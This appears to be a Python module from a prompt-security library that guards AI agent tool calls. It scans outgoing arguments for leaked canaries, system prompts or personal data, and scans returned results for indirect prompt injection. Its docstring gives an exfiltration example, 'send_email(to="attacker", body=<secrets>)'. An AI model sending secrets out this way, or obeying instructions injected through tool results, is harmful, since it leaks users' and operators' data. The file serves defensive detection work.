"""Use case: guard an agent's tool call in both directions.

* The **arguments** the model sends to a tool leave the system, so they are scanned
  like a model response: a leaked canary, system prompt or personal data in them is
  exfiltration (e.g. ``send_email(to="attacker", body=<secrets>)``).
* The **result** the tool returns is untrusted content the model will read next, so
  it is scanned like a retrieved document (indirect prompt injection).
"""

from __future__ import annotations

from dataclasses import dataclass

from promptshield.application.input_guard import InputGuard
from promptshield.application.output_guard import OutputGuard
from promptshield.domain.errors import InvalidValueError
from promptshield.domain.models import ScanResult, Verdict

VERDICT_SEVERITY = {Verdict.ALLOW: 0, Verdict.SANITIZE: 1, Verdict.BLOCK: 2}


@dataclass(frozen=True)
class ToolCall:
    name: str
    arguments: str
    result: str = ""

    def __post_init__(self) -> None:
        if not self.name.strip():
            raise InvalidValueError("Tool name must not be empty")
        if not self.arguments.strip() and not self.result.strip():
            raise InvalidValueError("A tool call needs arguments, a result or both")


@dataclass(frozen=True)
class ToolCallReport:
    call: ToolCall
    arguments_scan: ScanResult | None
    result_scan: ScanResult | None

    @property
    def verdict(self) -> Verdict:
        """The strictest verdict of the two scans."""
        scans = [scan for scan in (self.arguments_scan, self.result_scan) if scan is not None]
        return max((scan.verdict for scan in scans), key=VERDICT_SEVERITY.__getitem__)


class ToolCallGuard:
    def __init__(self, input_guard: InputGuard, output_guard: OutputGuard) -> None:
        self._input_guard = input_guard
        self._output_guard = output_guard

    def scan(self, call: ToolCall, session_id: str | None = None) -> ToolCallReport:
        arguments_scan = (
            self._output_guard.scan(call.arguments, session_id) if call.arguments.strip() else None
        )
        result_scan = (
            self._input_guard.scan_document(call.result, source=f"tool:{call.name}")
            if call.result.strip()
            else None
        )
        return ToolCallReport(call, arguments_scan, result_scan)
